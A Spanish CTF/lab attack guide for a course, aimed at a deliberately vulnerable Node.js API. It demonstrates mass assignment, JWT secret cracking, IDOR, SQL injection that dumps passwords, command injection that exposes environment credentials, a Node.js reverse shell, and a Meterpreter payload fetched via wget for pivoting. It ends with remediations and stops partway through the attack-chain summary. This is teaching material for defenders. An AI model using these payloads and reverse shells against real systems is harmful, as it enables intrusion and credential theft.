# Guía de Ataque — API REST Vulnerable (Node.js ESM)
## CFT Valparaíso 2026 — Desarrollo de Software Seguro

---

## Índice

1. [Contexto y objetivos](#1-contexto-y-objetivos)
2. [Topología y puntos de acceso](#2-topología-y-puntos-de-acceso)
3. [Configuración de clientes API](#3-configuración-de-clientes-api)
   - 3.1 [Postman](#31-postman)
   - 3.2 [Insomnia](#32-insomnia)
   - 3.3 [Thunder Client (VS Code)](#33-thunder-client-vs-code)
4. [Fase 1 — Reconocimiento de la API](#4-fase-1--reconocimiento-de-la-api)
5. [Fase 2 — Mass Assignment (elevar privilegios al registrarse)](#5-fase-2--mass-assignment)
6. [Fase 3 — Autenticación y JWT con secret débil](#6-fase-3--autenticación-y-jwt-con-secret-débil)
7. [Fase 4 — IDOR (Insecure Direct Object Reference)](#7-fase-4--idor)
8. [Fase 5 — SQL Injection en endpoint de búsqueda](#8-fase-5--sql-injection)
9. [Fase 6 — Command Injection → FLAG](#9-fase-6--command-injection--flag)
10. [Fase 7 — Pivoting a la red corporativa via API](#10-fase-7--pivoting-a-la-red-corporativa-via-api)
11. [Resumen de hallazgos y plantilla de informe](#11-resumen-de-hallazgos-y-plantilla-de-informe)

---

## 1. Contexto y objetivos

La API REST `empresa-api-rest` es un servicio Node.js construido con Express y módulos ESM (`"type": "module"`). Simula el backend de una empresa que expone datos de empleados y herramientas de administración de red.

El contenedor es **dual-homed**: tiene una interfaz en la DMZ y otra en la red corporativa, lo que lo convierte en un segundo punto de pivote hacia los servicios internos.

### Vulnerabilidades presentes (OWASP API Security Top 10)

| # | Vulnerabilidad | Endpoint afectado | Severidad |
|---|----------------|-------------------|-----------|
| 1 | **Mass Assignment** | `POST /api/auth/register` | Alta |
| 2 | **JWT secret débil** | Todos los endpoints con auth | Alta |
| 3 | **IDOR** | `GET /api/employees/:id` | Media |
| 4 | **SQL Injection** | `GET /api/employees/search?q=` | Crítica |
| 5 | **Command Injection** | `GET /api/admin/ping?host=` | Crítica |
| 6 | **Passwords en texto plano** | `GET /api/admin/users` | Alta |
| 7 | **CORS wildcard** | Todos | Baja |
| 8 | **Info disclosure** | `GET /` + cabecera `X-Powered-By` | Baja |

### Objetivo del lab

Obtener el flag ubicado en `/flag_api.txt` dentro del contenedor, accesible únicamente a través de la vulnerabilidad de Command Injection.

```
FLAG{F6_API_N0D3_CMD_1NJ3CT10N_CFT2026}
```

---

## 2. Topología y puntos de acceso

```
┌─────────────────────────────────────────────────────┐
│                    RED DMZ (10.50.10.0/24)          │
│                                                     │
│  [Kali 10.50.10.99] ──────► [API REST 10.50.10.20] │
│                                      │              │
└──────────────────────────────────────┼──────────────┘
                                       │ eth1
                             ┌─────────▼──────────────┐
                             │ RED CORPORATIVA         │
                             │ 10.50.20.15 (API)       │
                             │ 10.50.20.20 (MySQL)     │
                             │ 10.50.20.30 (FTP)       │
                             │ 10.50.20.40 (SSH)       │
                             │ 10.50.20.50 (SMB)       │
                             └────────────────────────┘
```

### URLs de acceso según origen

| Desde dónde atacas | URL base |
|--------------------|----------|
| Windows (navegador / Postman / Insomnia / Thunder Client) | `http://localhost:3001` |
| Kali Linux (dentro del contenedor) | `http://10.50.10.20:3000` |
| Red interna via pivot (proxychains) | `http://10.50.20.15:3000` |

> **Nota:** el puerto 3001 en el host de Windows es el mapeo del puerto 3000 interno del contenedor (`3001:3000` en docker-compose.yml). La API escucha en el contenedor en el puerto 3000, pero desde Windows se accede por el 3001.

---

## 3. Configuración de clientes API

Los tres clientes funcionan de la misma manera para este lab. La diferencia es solo la interfaz gráfica. En todos los casos:

- URL base: `http://localhost:3001`
- Content-Type: `application/json`
- Authorization: `Bearer <token>` (una vez que se obtiene el JWT)

---

### 3.1 Postman

#### Crear una colección para el lab

1. Abrir Postman → **New** → **Collection** → nombrarla `CFT API Vulnerable`
2. En la colección, ir a la pestaña **Variables** y agregar:

| Variable | Initial Value | Current Value |
|----------|--------------|---------------|
| `base_url` | `http://localhost:3001` | `http://localhost:3001` |
| `token` | *(vacío)* | *(se llenará después)* |

3. En cada request usar `{{base_url}}` en la URL y `Bearer {{token}}` en Authorization.

#### Guardar el token automáticamente tras el login

En el request de `POST /api/auth/login`, ir a la pestaña **Tests** y agregar:

```javascript
const res = pm.response.json();
if (res.token) {
    pm.collectionVariables.set("token", res.token);
    console.log("Token guardado:", res.token);
}
```

Así, cada vez que hagas login el token se guarda automáticamente en la variable `{{token}}`.

#### Configurar Authorization global

En la colección → pestaña **Authorization**:
- Type: `Bearer Token`
- Token: `{{token}}`

Todos los requests dentro de la colección heredarán este header automáticamente (seleccionar "Inherit auth from parent").

---

### 3.2 Insomnia

#### Crear un proyecto

1. **New Project** → `CFT API Vulnerable`
2. Dentro del proyecto, crear un **New Collection**

#### Usar variables de entorno

1. Ir al ícono de engranaje (arriba a la derecha) → **Manage Environments**
2. Crear environment `Lab Local`:

```json
{
  "base_url": "http://localhost:3001",
  "token": ""
}
```

3. En los requests usar `{{ _.base_url }}` y `{{ _.token }}`

#### Guardar el token tras el login

Insomnia soporta **Response → Body** como variable dinámica:

1. En el request de login, después de ejecutarlo, hacer clic en la respuesta
2. En otro request que necesite el token, en el campo `Authorization → Bearer Token`, escribir:

```
{% response 'body', 'req_login_id', 'b64::JHRva2Vu::46bnbv', 'never', 60 %}
```

O bien, copiar el token manualmente del response y pegarlo en el environment `token`.

#### Configurar Authorization

En cada request que requiera auth:
- Pestaña **Auth** → tipo **Bearer Token** → valor `{{ _.token }}`

---

### 3.3 Thunder Client (VS Code)

Thunder Client es la opción más conveniente si ya estás trabajando en VS Code.

#### Instalación

En VS Code → Extensions → buscar `Thunder Client` → instalar.

#### Crear una colección

1. Thunder Client panel (ícono de rayo en la barra lateral)
2. **Collections** → **New Collection** → `CFT API Vulnerable`
3. Dentro de la colección, crear carpetas: `Auth`, `Employees`, `Admin`

#### Variables de entorno

1. Ir a **Env** (pestaña en Thunder Client)
2. **New Environment** → `Lab Local`:

```json
{
  "base_url": "http://localhost:3001",
  "token": ""
}
```

3. Activar el environment con el selector de arriba a la derecha.

#### Guardar token automáticamente

En el request de login → pestaña **Tests**:

```javascript
var json = tc.response.json;
tc.setVar("token", json.token);
```

#### Configurar Authorization

En cada request que requiera auth:
- Pestaña **Auth** → tipo **Bearer Token** → `{{token}}`

---

## 4. Fase 1 — Reconocimiento de la API

### 4.1 Descubrimiento desde Kali (nmap)

```bash
# Desde el contenedor Kali
nmap -sV -p 3000 10.50.10.20
```

Salida esperada:

```
PORT     STATE SERVICE VERSION
3000/tcp open  http    Node.js Express
```

### 4.2 Fingerprinting con curl

```bash
# Desde Kali
curl -I http://10.50.10.20:3000/
```

Salida:

```
HTTP/1.1 200 OK
X-Powered-By: Node.js/Express empresa-api v1.0   ← revela stack tecnológico
Content-Type: application/json; charset=utf-8
Access-Control-Allow-Origin: *                    ← CORS wildcard
```

> **Hallazgo:** La cabecera `X-Powered-By` revela el stack. El CORS wildcard (`*`) permite que cualquier origen web haga requests a la API.

### 4.3 Leer el índice de endpoints (sin autenticación)

**Desde Kali:**
```bash
curl http://10.50.10.20:3000/ | python3 -m json.tool
```

**Desde cliente gráfico (Postman / Insomnia / Thunder Client):**

```
GET http://localhost:3001/
```

Respuesta:

```json
{
  "servicio": "CFT Valparaíso — API REST Empresarial",
  "version": "1.0.0",
  "endpoints": [
    "POST /api/auth/login",
    "POST /api/auth/register",
    "GET  /api/employees",
    "GET  /api/employees/search?q=<nombre>",
    "GET  /api/employees/:id",
    "GET  /api/admin/ping?host=<ip>",
    "GET  /api/admin/users",
    "GET  /api/admin/hint"
  ]
}
```

> **Hallazgo:** La API expone el mapa completo de sus endpoints sin autenticación. Esto es información de reconocimiento valiosa para un atacante — un informe real documentaría esto como *Information Disclosure*.

---

## 5. Fase 2 — Mass Assignment

### ¿Qué es Mass Assignment?

Mass Assignment ocurre cuando la API acepta campos del body del request y los asigna directamente al modelo/base de datos sin validar cuáles campos el cliente tiene permitido enviar. En este caso, el endpoint de registro acepta el campo `role` desde el body del cliente.

**Código vulnerable (`src/routes/auth.mjs`):**

```javascript
// Vulnerable: acepta 'role' del body sin validar
const assignedRole = role ?? 'user';
await pool.query(
    'INSERT INTO api_usuarios (username, password, role) VALUES (?, ?, ?)',
    [username, password, assignedRole]
);
```

### 5.1 Registro normal (sin ataque)

**Request:**
```
POST http://localhost:3001/api/auth/register
Content-Type: application/json

{
  "username": "estudiante",
  "password": "mi_password"
}
```

**Respuesta:**
```json
{
  "message": "Usuario creado",
  "username": "estudiante",
  "role": "user"
}
```

### 5.2 Explotación: registrar usuario con rol admin

**Request:**
```
POST http://localhost:3001/api/auth/register
Content-Type: application/json

{
  "username": "hacker",
  "password": "pass123",
  "role": "admin"
}
```

**Respuesta:**
```json
{
  "message": "Usuario creado",
  "username": "hacker",
  "role": "admin"
}
```

> **El campo `role` no debería poder ser enviado por el cliente.** La API debería ignorarlo y siempre asignar `"user"` al crear una cuenta. Al no validar esto, cualquier usuario puede auto-asignarse el rol de administrador.

**Desde Kali con curl:**
```bash
curl -sX POST http://10.50.10.20:3000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username":"hacker","password":"pass123","role":"admin"}' \
  | python3 -m json.tool
```

---

## 6. Fase 3 — Autenticación y JWT con secret débil

### 6.1 Obtener el token JWT

**Request:**
```
POST http://localhost:3001/api/auth/login
Content-Type: application/json

{
  "username": "hacker",
  "password": "pass123"
}
```

**Respuesta:**
```json
{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6NCwidXNlcm5hbWUiOiJoYWNrZXIiLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3MTg0NzIwMDAsImV4cCI6MTcxODU1ODQwMH0.XXXX",
  "role": "admin",
  "message": "Bienvenido, hacker"
}
```

Copiar el token y guardarlo en la variable de entorno `token` de tu cliente.

**Desde Kali (guardando el token en una variable de shell):**
```bash
TOKEN=$(curl -s -X POST http://10.50.10.20:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"hacker","password":"pass123"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")

echo $TOKEN
```

### 6.2 Analizar el JWT

El token JWT tiene **tres partes** separadas por puntos (`.`):

```
HEADER . PAYLOAD . SIGNATURE
  ①         ②         ③
```

Cada parte está codificada en **Base64url** (variante de Base64 que usa `-` en vez de `+` y `_` en vez de `/`, sin padding `=`). El comando `base64 -d` estándar solo maneja Base64 clásico, por eso hay que hacer dos ajustes:

1. Extraer **solo la segunda parte** (el payload) con `cut`
2. Convertir de Base64url a Base64 estándar con `tr`

#### Método A — Shell (una línea)

```bash
# Asegúrate de que $TOKEN tiene el JWT completo
echo $TOKEN | cut -d'.' -f2 | tr -- '-_' '+/' | base64 -d 2>/dev/null | python3 -m json.tool
```

- `cut -d'.' -f2` → extrae solo el payload (segunda parte)
- `tr -- '-_' '+/'` → convierte Base64url a Base64 estándar
- `base64 -d` → decodifica
- `python3 -m json.tool` → formatea el JSON

Resultado:
```json
{
  "id": 5,
  "username": "hacker",
  "role": "admin",
  "iat": 1781669112,
  "exp": 1781755512
}
```

#### Método B — Python (más robusto, maneja el padding automáticamente)

```bash
python3 -c "
import base64, json, sys

token = '$TOKEN'
parts = token.split('.')

for i, nombre in enumerate(['Header', 'Payload']):
    segmento = parts[i]
    # base64url -> agregar padding si falta
    segmento += '=' * (4 - len(segmento) % 4)
    decodificado = base64.urlsafe_b64decode(segmento)
    print(f'--- {nombre} ---')
    print(json.dumps(json.loads(decodificado), indent=2, ensure_ascii=False))
"
```

Resultado:
```
--- Header ---
{
  "alg": "HS256",
  "typ": "JWT"
}
--- Payload ---
{
  "id": 5,
  "username": "hacker",
  "role": "admin",
  "iat": 1781669112,
  "exp": 1781755512
}
```

> **Por qué falla el comando simple:** `echo TOKEN | base64 -d` intenta decodificar el token completo como un único bloque Base64. El decoder lee hasta el primer carácter inválido (el punto `.`), decodifica solo el header y para. Por eso siempre devuelve `{"alg":"HS256","typ":"JWT"}` — que es el header, no el payload.

### 6.3 Crackear el secret JWT

El servidor firma el token con `JWT_SECRET=secret` — una palabra de diccionario trivial.

> **Problema frecuente en Docker:** hashcat requiere GPU (OpenCL/CUDA). Dentro de un contenedor sin passthrough de GPU obtendrás el error `CL_PLATFORM_NOT_FOUND_KHR`. Usa una de las tres alternativas siguientes.

---

#### Opción A — hashcat con `--force` (CPU, la más rápida de escribir)

El flag `--force` fuerza el modo CPU sin GPU. Es más lento, pero funciona en cualquier contenedor:

```bash
echo "$TOKEN" > jwt.txt
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt --force
```

Resultado esperado:
```
eyJhbGc...<token completo>:secret

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 16500 (JWT Tokens)
```

---

#### Opción B — Script Python (sin GPU, siempre funciona, más educativa)

Esta opción replica exactamente lo que hace hashcat: recalcula la firma HMAC-SHA256 con cada palabra del diccionario y la compara contra la firma real del token.

```bash
python3 << 'EOF'
import hmac, hashlib, base64, sys

TOKEN = input("Pega el token JWT completo y presiona Enter:\n> ").strip()

parts = TOKEN.split('.')
if len(parts) != 3:
    sys.exit("[-] Token inválido (debe tener 3 partes separadas por '.')")

message   = (parts[0] + '.' + parts[1]).encode('ascii')
sig_pad   = parts[2] + '=' * (4 - len(parts[2]) % 4)
signature = base64.urlsafe_b64decode(sig_pad)

wordlist = '/usr/share/wordlists/rockyou.txt'
print(f"[*] Probando contra {wordlist} ...")

with open(wordlist, 'rb') as f:
    for i, line in enumerate(f):
        secret = line.rstrip(b'\r\n')
        calc   = hmac.new(secret, message, hashlib.sha256).digest()
        if hmac.compare_digest(calc, signature):
            print(f"\n[+] SECRET ENCONTRADO: {secret.decode('utf-8', errors='replace')}")
            print(f"[*] Palabras probadas: {i + 1}")
            sys.exit(0)
        if i % 100_000 == 0 and i > 0:
            print(f"[*] {i:,} palabras probadas...")

print("[-] Secret no encontrado en el diccionario")
EOF
```

Como `"secret"` está entre las primeras palabras de rockyou.txt, el script lo encuentra en menos de un segundo:

```
[*] Probando contra /usr/share/wordlists/rockyou.txt ...

[+] SECRET ENCONTRADO: secret
[*] Palabras probadas: 21
```

---

#### Opción C — jwt_tool (si está instalado en Kali)

`jwt_tool` es una herramienta Python específica para auditar JWT que incluye modo de crackeo de secret:

```bash
# Verificar si está disponible
jwt_tool --help 2>/dev/null || python3 /opt/jwt_tool/jwt_tool.py --help

# Crackear el secret (flag -C = crack, -d = diccionario)
jwt_tool "$TOKEN" -C -d /usr/share/wordlists/rockyou.txt
```

Resultado:
```
[+] eyJhbGc... secret
[+] FOUND: secret
```

---

#### ¿Por qué funciona esto? — Concepto HMAC-SHA256

Un JWT HS256 se construye así:

```
firma = HMAC-SHA256(
    key     = "secret",
    message = base64url(header) + "." + base64url(payload)
)
token = base64url(header) + "." + base64url(payload) + "." + base64url(firma)
```

El ataque de diccionario prueba cada palabra como `key`, recalcula la firma y la compara con la del token real. Si coinciden, la palabra es el secret. Con un secret tan débil como `"secret"`, el ataque tarda milisegundos.

> **Implicación:** con el secret comprometido, un atacante puede **forjar tokens arbitrarios** — por ejemplo, cambiar `"role":"user"` a `"role":"admin"` en el payload y firmar el token modificado con el secret robado. No necesita credenciales de ningún usuario.

> **Hallazgo:** El secret `"secret"` es una palabra de diccionario. Con el secret comprometido, un atacante puede forjar tokens JWT arbitrarios — incluyendo tokens que digan ser administradores con IDs de usuarios existentes.

---

## 7. Fase 4 — IDOR

### ¿Qué es IDOR?

Insecure Direct Object Reference ocurre cuando la API permite acceder a recursos usando un identificador sin verificar que el usuario autenticado tiene permiso sobre ese recurso específico.

### 7.1 Listar todos los empleados

**Request:**
```
GET http://localhost:3001/api/employees
Authorization: Bearer {{token}}
```

Devuelve todos los empleados con datos sensibles: salario, teléfono, email, fecha de ingreso.

### 7.2 Acceder a empleado específico por ID

**Request:**
```
GET http://localhost:3001/api/employees/1
Authorization: Bearer {{token}}
```

```
GET http://localhost:3001/api/employees/5
Authorization: Bearer {{token}}
```

Iterar de 1 a 10 para obtener todos los registros.

> **Hallazgo:** Cualquier usuario autenticado puede acceder a los datos de cualquier empleado simplemente cambiando el número en la URL. La API no verifica que el usuario sea el propietario del recurso ni que tenga permisos elevados para verlo. Los datos devueltos incluyen salario, RUT y teléfono personal.

**Desde Kali — iterar todos los IDs:**
```bash
for id in {1..10}; do
  echo "=== Empleado $id ==="
  curl -s -H "Authorization: Bearer $TOKEN" \
    http://10.50.10.20:3000/api/employees/$id | python3 -m json.tool
done
```

---

## 8. Fase 5 — SQL Injection

### ¿Por qué existe este SQLi?

El endpoint de búsqueda construye la query concatenando el parámetro `q` directamente en el string SQL, sin usar consultas parametrizadas:

**Código vulnerable (`src/routes/employees.mjs`):**

```javascript
// Vulnerable: q se interpola directamente
const [rows] = await pool.query(
    `SELECT id, nombre, apellido, cargo, departamento, email
       FROM empleados
      WHERE nombre LIKE '%${q}%'
         OR apellido LIKE '%${q}%'`
);
// Y además, el error SQL se devuelve completo al cliente:
res.status(500).json({ error: err.message });
```

### 8.1 Detección: romper la query

**Request:**
```
GET http://localhost:3001/api/employees/search?q='
Authorization: Bearer {{token}}
```

**Respuesta (error SQL expuesto):**
```json
{
  "error": "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '%'' OR apellido LIKE '%''..."
}
```

> El mensaje de error de MySQL es información directa para el atacante sobre la estructura de la query.

### 8.2 Identificar número de columnas con ORDER BY

```
GET http://localhost:3001/api/employees/search?q=' ORDER BY 6-- -
```
Sin error → hay al menos 6 columnas.

```
GET http://localhost:3001/api/employees/search?q=' ORDER BY 7-- -
```
Con error → la query devuelve exactamente 6 columnas.

### 8.3 UNION SELECT — extraer la base de datos actual

**Request:**
```
GET http://localhost:3001/api/employees/search?q=' UNION SELECT null,database(),null,null,null,null-- -
Authorization: Bearer {{token}}
```

**Respuesta:**
```json
[
  {
    "id": null,
    "nombre": "cft_valparaiso",
    "apellido": null,
    "cargo": null,
    "departamento": null,
    "email": null
  }
]
```

### 8.4 UNION SELECT — volcar tabla api_usuarios (passwords en texto plano)

```
GET http://localhost:3001/api/employees/search?q=' UNION SELECT id,username,password,role,activo,null FROM api_usuarios-- -
Authorization: Bearer {{token}}
```

**Respuesta:**
```json
[
  { "id": 1, "nombre": "api_admin", "apellido": "password",  "cargo": "admin",  "departamento": 1 },
  { "id": 2, "nombre": "jperez",   "apellido": "user1pass", "cargo": "user",   "departamento": 1 },
  { "id": 3, "nombre": "mgarcia",  "apellido": "letmein",   "cargo": "user",   "departamento": 1 }
]
```

> **Hallazgo doble:** SQL Injection permite exfiltrar datos de cualquier tabla de la base de datos, Y se descubre que las contraseñas de `api_usuarios` están almacenadas en **texto plano** (no hasheadas), lo cual es una vulnerabilidad adicional crítica.

**Desde Kali con curl (URL encoding del payload):**
```bash
curl -s -G \
  --data-urlencode "q=' UNION SELECT id,username,password,role,activo,null FROM api_usuarios-- -" \
  -H "Authorization: Bearer $TOKEN" \
  http://10.50.10.20:3000/api/employees/search \
  | python3 -m json.tool
```

### 8.5 Volcar tabla de usuarios del sistema (hashes MD5)

```
GET http://localhost:3001/api/employees/search?q=' UNION SELECT id,usuario,password_hash,rol,activo,null FROM usuarios_sistema-- -
Authorization: Bearer {{token}}
```

---

## 9. Fase 6 — Command Injection → FLAG

### ¿Por qué existe esta vulnerabilidad?

El endpoint `/api/admin/ping` llama directamente a `exec()` de Node.js con el parámetro `host` sin ninguna sanitización:

**Código vulnerable (`src/routes/admin.mjs`):**

```javascript
exec(`ping -c 2 ${host}`, { timeout: 6000 }, (_err, stdout, stderr) => {
    res.json({ host, output: stdout || stderr });
});
```

El shell interpreta `;` como separador de comandos. Lo que la aplicación ejecuta es:

```bash
ping -c 2 <lo que tú envíes>
```

Si envías `; cat /flag_api.txt`, el shell ejecuta:

```bash
ping -c 2 ; cat /flag_api.txt
```

Dos comandos separados: el ping (que falla sin host) y el `cat` que lee el flag.

### 9.1 Verificar que el endpoint existe (requiere rol admin)

**Request:**
```
GET http://localhost:3001/api/admin/hint
Authorization: Bearer {{token}}
```

**Respuesta:**
```json
{
  "pista": "La flag no está en la base de datos. Busca un endpoint de administración que ejecute comandos del sistema. Necesitarás acceso de administrador. Pista: /api/admin/ping"
}
```

### 9.2 Uso legítimo del endpoint

**Request:**
```
GET http://localhost:3001/api/admin/ping?host=10.50.20.20
Authorization: Bearer {{token}}
```

**Respuesta:**
```json
{
  "host": "10.50.20.20",
  "output": "PING 10.50.20.20 (10.50.20.20): 56 data bytes\n64 bytes from 10.50.20.20: seq=0 ttl=64 time=0.123 ms\n..."
}
```

### 9.3 Prueba de inyección: verificar RCE con `id`

**Request:**
```
GET http://localhost:3001/api/admin/ping?host=;id
Authorization: Bearer {{token}}
```

**Respuesta:**
```json
{
  "host": ";id",
  "output": "uid=0(root) gid=0(root) groups=0(root)\n"
}
```

> El contenedor corre como root. Cualquier comando que inyectes se ejecuta con privilegios de root dentro del contenedor.

### 9.4 Obtener el FLAG

**Request:**
```
GET http://localhost:3001/api/admin/ping?host=;cat /flag_api.txt
Authorization: Bearer {{token}}
```

**Respuesta:**
```json
{
  "host": ";cat /flag_api.txt",
  "output": "FLAG{F6_API_N0D3_CMD_1NJ3CT10N_CFT2026}\n\n[!] HALLAZGO — Command Injection..."
}
```

### 9.5 Exploración adicional vía RCE

**Ver variables de entorno (pueden contener credenciales):**
```
GET http://localhost:3001/api/admin/ping?host=;env
```

Salida relevante:
```
DB_HOST=10.50.20.20
DB_USER=root
DB_PASS=root_compromised_pass
DB_NAME=cft_valparaiso
JWT_SECRET=secret
```

> Todas las credenciales de la base de datos están expuestas como variables de entorno del proceso.

**Ver interfaces de red (confirmar dual-homed):**
```
GET http://localhost:3001/api/admin/ping?host=;ip addr show
```

```
eth0: 10.50.10.20/24   ← DMZ
eth1: 10.50.20.15/24   ← RED CORPORATIVA
```

**Listar el filesystem:**
```
GET http://localhost:3001/api/admin/ping?host=;ls -la /
GET http://localhost:3001/api/admin/ping?host=;ls -la /app/src/
```

**Desde Kali con curl:**
```bash
curl -s -G \
  --data-urlencode "host=;cat /flag_api.txt" \
  -H "Authorization: Bearer $TOKEN" \
  http://10.50.10.20:3000/api/admin/ping \
  | python3 -m json.tool
```

---

## 10. Fase 7 — Pivoting a la red corporativa via API

El contenedor `empresa-api-rest` tiene la IP `10.50.20.15` en la red corporativa. Dado que ya tenemos RCE via Command Injection, podemos usar este contenedor como **segundo punto de pivote** hacia `10.50.20.0/24`, independientemente de haber comprometido DVWA.

### Estrategia

Usaremos la vulnerabilidad de Command Injection para ejecutar una **reverse shell en Node.js** desde el contenedor de la API hacia Kali. Luego, desde esa sesión, configuraremos una ruta hacia la red interna.

Node.js está garantizado en el contenedor (es el runtime de la API), por lo que es la técnica más confiable independientemente de qué otros binarios estén instalados en Alpine.

---

### 10.1 Preparar el listener en Kali

Abrir una nueva terminal en el contenedor Kali:

```bash
# Escuchar conexiones entrantes en puerto 6666
nc -lvnp 6666
```

### 10.2 Inyectar la reverse shell en Node.js

El payload usa únicamente módulos nativos de Node.js (`net` y `child_process`), sin dependencias externas:

**Desde Kali (url-encoded):**
```bash
PAYLOAD='node -e "const n=require(\"net\"),cp=require(\"child_process\"),c=new n.Socket();c.connect(6666,\"10.50.10.99\",()=>{const s=cp.spawn(\"/bin/sh\",[\"-i\"]);c.pipe(s.stdin);s.stdout.pipe(c);s.stderr.pipe(c)});"'

curl -s -G \
  --data-urlencode "host=; $PAYLOAD" \
  -H "Authorization: Bearer $TOKEN" \
  http://10.50.10.20:3000/api/admin/ping
```

**Desde cliente gráfico (Postman / Insomnia / Thunder Client):**

```
GET http://localhost:3001/api/admin/ping?host=; node -e "const n=require('net'),cp=require('child_process'),c=new n.Socket();c.connect(6666,'10.50.10.99',()=>{const s=cp.spawn('/bin/sh',['-i']);c.pipe(s.stdin);s.stdout.pipe(c);s.stderr.pipe(c)});"
Authorization: Bearer {{token}}
```

> Nota: en los clientes gráficos, el campo de query params maneja automáticamente el URL encoding. Escribe el payload en el campo `host` del query param sin necesidad de encodear.

### 10.3 Recibir la shell en Kali

En la terminal donde estaba `nc` escuchando:

```
$ nc -lvnp 6666
Listening on 0.0.0.0 6666
Connection received on 10.50.10.20 49234
/bin/sh: can't access tty; job control turned off
# id
uid=0(root) gid=0(root) groups=0(root)
# hostname
empresa-api-rest
# ip addr show eth1 | grep inet
    inet 10.50.20.15/24
```

Tenemos una shell como root dentro del contenedor de la API, con acceso a la red `10.50.20.0/24`.

### 10.4 Verificar acceso a la red interna desde la API

Desde la shell obtenida:

```bash
# Verificar que llegamos al MySQL interno
ping -c 2 10.50.20.20

# Verificar FTP
ping -c 2 10.50.20.30

# Escanear puertos con el comando de node disponible
node -e "
const net = require('net');
const hosts = ['10.50.20.20','10.50.20.30','10.50.20.40','10.50.20.50'];
const ports = [3306, 21, 22, 445];
hosts.forEach((h, i) => {
  const c = new net.Socket();
  c.setTimeout(1000);
  c.connect(ports[i], h, () => { console.log(h + ':' + ports[i] + ' OPEN'); c.destroy(); });
  c.on('error', () => c.destroy());
  c.on('timeout', () => c.destroy());
});
"
```

Resultado esperado:
```
10.50.20.20:3306 OPEN
10.50.20.30:21   OPEN
10.50.20.40:22   OPEN
10.50.20.50:445  OPEN
```

### 10.5 Upgrade a sesión Meterpreter (opcional — para usar autoroute)

Si quieres aprovechar el módulo `autoroute` de Metasploit con esta sesión:

**Paso 1 — Generar payload ELF desde Kali (en otra terminal):**
```bash
msfvenom \
  -p linux/x86/meterpreter/reverse_tcp \
  LHOST=10.50.10.99 \
  LPORT=7777 \
  -f elf \
  -o /tmp/msf_api
```

**Paso 2 — Subir el payload via wget desde la shell de la API:**

Primero, servir el archivo desde Kali:
```bash
# En otra terminal de Kali
python3 -m http.server 8080 -d /tmp
```

Desde la shell de la API:
```bash
wget http://10.50.10.99:8080/msf_api -O /tmp/msf_api
chmod +x /tmp/msf_api
```

**Paso 3 — Configurar listener en Metasploit:**
```bash
msfconsole -q
use exploit/multi/handler
set payload linux/x86/meterpreter/reverse_tcp
set LHOST 10.50.10.99
set LPORT 7777
set ExitOnSession false
exploit -j
```

**Paso 4 — Ejecutar el payload desde la shell:**
```bash
/tmp/msf_api &
```

**Paso 5 — Configurar autoroute desde la nueva sesión:**
```bash
# En msfconsole, cuando llega la sesión (ej: sesión 3)
use post/multi/manage/autoroute
set SESSION 3
set SUBNET 10.50.20.0
set NETMASK /24
run
```

```
[+] Route added: 10.50.20.0/24 via Session 3
```

Ahora tienes **dos rutas** hacia la red interna: una vía DVWA (sesión 1 o 2) y otra vía la API (sesión 3).

### 10.6 Acceso directo al MySQL desde la shell de la API

Sin necesidad de Metasploit, desde la shell obtenida se puede acceder directamente al MySQL ya que el contenedor de la API tiene conectividad directa:

```bash
# Node.js tiene el módulo mysql2 instalado en /app/node_modules
# Podemos usarlo para consultar la DB directamente
node -e "
const mysql = require('/app/node_modules/mysql2/promise');
(async () => {
  const conn = await mysql.createConnection({
    host: '10.50.20.20', user: 'root',
    password: 'root_compromised_pass', database: 'cft_valparaiso'
  });
  const [rows] = await conn.query('SELECT * FROM _flag_ctf');
  console.log(rows);
  await conn.end();
})();
"
```

---

## 11. Resumen de hallazgos y plantilla de informe

### Tabla de hallazgos

| # | Vulnerabilidad | Endpoint | CVSS | Impacto | Recomendación |
|---|----------------|----------|------|---------|---------------|
| 1 | Information Disclosure — índice de endpoints público | `GET /` | 3.1 | Bajo | Eliminar el endpoint de índice en producción o protegerlo con auth |
| 2 | Information Disclosure — cabecera X-Powered-By | Todos | 3.1 | Bajo | Eliminar la cabecera con `app.disable('x-powered-by')` |
| 3 | CORS wildcard | Todos | 4.3 | Medio | Restringir `Access-Control-Allow-Origin` a dominios autorizados |
| 4 | Mass Assignment | `POST /api/auth/register` | 8.1 | Alto | Usar allowlist de campos aceptados; nunca leer `role` del body del cliente |
| 5 | JWT secret débil | Todos (auth) | 7.5 | Alto | Usar un secret aleatorio de mínimo 256 bits; rotar periódicamente |
| 6 | IDOR | `GET /api/employees/:id` | 6.5 | Medio | Verificar que `req.user.id` tiene permiso sobre el recurso solicitado |
| 7 | SQL Injection | `GET /api/employees/search?q=` | 9.8 | Crítico | Usar siempre consultas parametrizadas (`?` con mysql2); nunca interpolar |
| 8 | Almacenamiento de passwords en texto plano | tabla `api_usuarios` | 7.5 | Alto | Usar bcrypt o argon2 para hashear contraseñas antes de almacenar |
| 9 | Command Injection (RCE) | `GET /api/admin/ping?host=` | 9.8 | Crítico | Usar `net.lookup()` nativo de Node.js; aplicar allowlist de hosts; nunca exec() con input del usuario |
| 10 | Exposición de credenciales en variables de entorno | `GET /api/admin/ping?host=;env` | 8.1 | Alto | No almacenar credenciales en env vars sin protección; usar secrets managers |

### Plantilla de hallazgo individual (para el informe)

```markdown
## Hallazgo #X — [Nombre de la vulnerabilidad]

**Servicio:** empresa-api-rest (10.50.10.20:3000)
**Endpoint:** [método + ruta]
**Severidad:** Crítica / Alta / Media / Baja
**CVSS:** [score]

### Descripción
[Explicar qué es la vulnerabilidad y por qué existe en este código]

### Evidencia
[Request enviado]
[Response recibido — con datos sensibles redactados si corresponde]

### Impacto
[Qué puede hacer un atacante si explota esto]

### Recomendación
[Cómo corregirlo — código o configuración específica]
```

### Cadena de ataque completa (resumen)

```
[1] Reconocimiento
    GET /  →  índice de endpoints expuesto (sin auth)
    nmap   →  X-Powered-By: Node.js/Express empresa-api v1.0

[2] Mass Assignment
    POST /api/auth/register  {"role":"admin"}
    →  cuenta con privilegios de administrador

[3] Autenticación
    POST /api/auth/login
    →  JWT firmado con secret débil "secret" (crackeable)

[4] IDOR
